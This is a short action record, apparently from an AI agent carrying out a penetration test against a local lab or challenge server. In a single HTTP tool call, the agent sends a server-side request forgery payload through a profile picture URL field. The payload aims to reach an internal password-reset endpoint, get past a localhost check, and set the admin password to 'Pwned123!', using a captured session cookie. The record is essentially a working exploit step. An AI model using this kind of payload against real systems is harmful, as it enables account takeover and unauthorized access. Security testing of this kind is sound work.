# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, server-side fetch of /reset_password should bypass localhost check","directly_call_identifier":"ssrf_reset_password_via_profile","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VybmFtZSI6InRlc3R1c2VyIn0.apToTw.5LAxZ1UqVFJkft1WDdq3okgUyuU","https":"auto","method":"POST","post-params":"profile_picture_url=http://127.0.0.1:32794/reset_password%3Fusername%3Dadmin%26newpassword%3DPwned123%21","redirect-times":"0","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32794/profile"}}
```

